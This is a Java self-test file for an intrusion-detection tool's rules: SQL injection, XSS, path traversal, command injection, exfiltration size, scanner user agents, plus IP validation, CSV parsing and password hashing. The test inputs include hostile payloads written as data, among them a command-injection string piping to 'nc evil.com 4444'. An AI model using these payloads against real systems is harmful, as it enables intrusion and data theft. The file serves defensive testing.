import java.time.LocalDateTime;
import java.util.List;

/**
 * Simple self-tests for the parts that do not need a database:
 * the pattern rules, IP validation, CSV parsing and password hashing.
 *
 * Run:  java -cp "out;lib/*" RuleTests
 */
public class RuleTests {

    private static int passed = 0;
    private static int failed = 0;

    public static void main(String[] args) {

        System.out.println("--- Pattern rules ---");
        expectMatch(new SqlInjectionRule(), "/login?user=admin' OR '1'='1", true);
        expectMatch(new SqlInjectionRule(), "/products?id=1 UNION SELECT password FROM users", true);
        expectMatch(new SqlInjectionRule(), "/search?q=admin'--", true);
        expectMatch(new SqlInjectionRule(), "/products?id=42", false);
        expectMatch(new SqlInjectionRule(), "/blog/union-of-students", false);

        expectMatch(new XssRule(), "/comment?text=<script>alert(1)</script>", true);
        expectMatch(new XssRule(), "/comment?text=%3Cscript%3Ealert(1)", true);   // URL encoded
        expectMatch(new XssRule(), "/profile?img=<img src=x onerror=alert(1)>", true);
        expectMatch(new XssRule(), "/comment?text=nice post", false);

        expectMatch(new PathTraversalRule(), "/download?file=../../etc/passwd", true);
        expectMatch(new PathTraversalRule(), "/download?file=%2e%2e%2f%2e%2e%2fsecret", true);
        expectMatch(new PathTraversalRule(), "/download?file=report.pdf", false);

        expectMatch(new CommandInjectionRule(), "/ping?host=8.8.8.8; whoami", true);
        expectMatch(new CommandInjectionRule(), "/ping?host=1.1.1.1 | nc evil.com 4444", true);
        expectMatch(new CommandInjectionRule(), "/ping?host=8.8.8.8", false);

        System.out.println("--- Simple rules ---");
        DetectionRule offHours = settings("OFF_HOURS_LOGIN", 5);
        check("Login at 02:30 is off-hours",
                new OffHoursLoginRule().check(log("10.0.0.1", "LOGIN_SUCCESS", null, 0, null, 2), offHours, null) != null);
        check("Login at 10:00 is fine",
                new OffHoursLoginRule().check(log("10.0.0.1", "LOGIN_SUCCESS", null, 0, null, 10), offHours, null) == null);

        DetectionRule exfil = settings("DATA_EXFILTRATION", 50);
        check("80 MB transfer is exfiltration",
                new DataExfiltrationRule().check(log("10.0.0.1", "FILE_TRANSFER", null, 80L * 1024 * 1024, null, 12), exfil, null) != null);
        check("2 MB transfer is fine",
                new DataExfiltrationRule().check(log("10.0.0.1", "FILE_TRANSFER", null, 2L * 1024 * 1024, null, 12), exfil, null) == null);

        check("sqlmap user agent detected",
                new ScannerToolRule().check(log("10.0.0.1", "WEB_REQUEST", null, 0, "sqlmap/1.7#stable", 12), null, null) != null);
        check("Chrome user agent is fine",
                new ScannerToolRule().check(log("10.0.0.1", "WEB_REQUEST", null, 0, "Mozilla/5.0 Chrome/120", 12), null, null) == null);

        System.out.println("--- IP validation ---");
        check("192.168.1.10 is valid", IpValidator.isValid("192.168.1.10"));
        check("300.1.1.1 is invalid", !IpValidator.isValid("300.1.1.1"));
        check("10.0.0 is invalid", !IpValidator.isValid("10.0.0"));
        check("010.0.0.1 is invalid (leading zero)", !IpValidator.isValid("010.0.0.1"));
        check("abc is invalid", !IpValidator.isValid("abc"));
        check("::1 is valid IPv6", IpValidator.isValid("::1"));
        check("0.0.0.0 is reserved", IpValidator.isReserved("0.0.0.0"));
        check("239.1.1.1 is reserved (multicast)", IpValidator.isReserved("239.1.1.1"));
        check("8.8.8.8 is not reserved", !IpValidator.isReserved("8.8.8.8"));

        System.out.println("--- CSV parser ---");
        List<String[]> rows = CsvParser.parse("a,b,c\r\n1,\"x, y\",\"say \"\"hi\"\"\"\n\n");
        check("CSV has 2 rows (blank line skipped)", rows.size() == 2);
        check("Comma inside quotes kept", rows.get(1)[1].equals("x, y"));
        check("Double quotes unescaped", rows.get(1)[2].equals("say \"hi\""));

        System.out.println("--- Passwords ---");
        String salt = PasswordUtil.generateSalt();
        String hash = PasswordUtil.hashPassword("Secret123!", salt);
        check("Correct password accepted", PasswordUtil.verifyPassword("Secret123!", salt, hash));
        check("Wrong password rejected", !PasswordUtil.verifyPassword("secret123!", salt, hash));
        check("Same password + different salt = different hash",
                !hash.equals(PasswordUtil.hashPassword("Secret123!", PasswordUtil.generateSalt())));

        System.out.println();
        System.out.println(passed + " passed, " + failed + " failed");

        if (failed > 0) {
            System.exit(1);
        }
    }

    // ---------- helpers ----------

    private static void expectMatch(PatternRule rule, String request, boolean shouldMatch) {
        NetworkLog log = log("10.0.0.1", "WEB_REQUEST", request, 0, null, 12);
        boolean matched = rule.check(log, null, null) != null;
        check(rule.getCode() + (shouldMatch ? " catches " : " ignores ") + request,
                matched == shouldMatch);
    }

    private static NetworkLog log(String ip, String type, String request, long bytes,
                                  String userAgent, int hour) {
        return new NetworkLog(LocalDateTime.now().withHour(hour).withMinute(30),
                ip, 80, "HTTP", type, request, bytes, userAgent);
    }

    private static DetectionRule settings(String code, int threshold) {
        return new DetectionRule(code, code, "", "HIGH", 10, threshold, "", null, true);
    }

    private static void check(String name, boolean ok) {
        if (ok) {
            passed++;
            System.out.println("  PASS  " + name);
        } else {
            failed++;
            System.out.println("  FAIL  " + name);
        }
    }
}
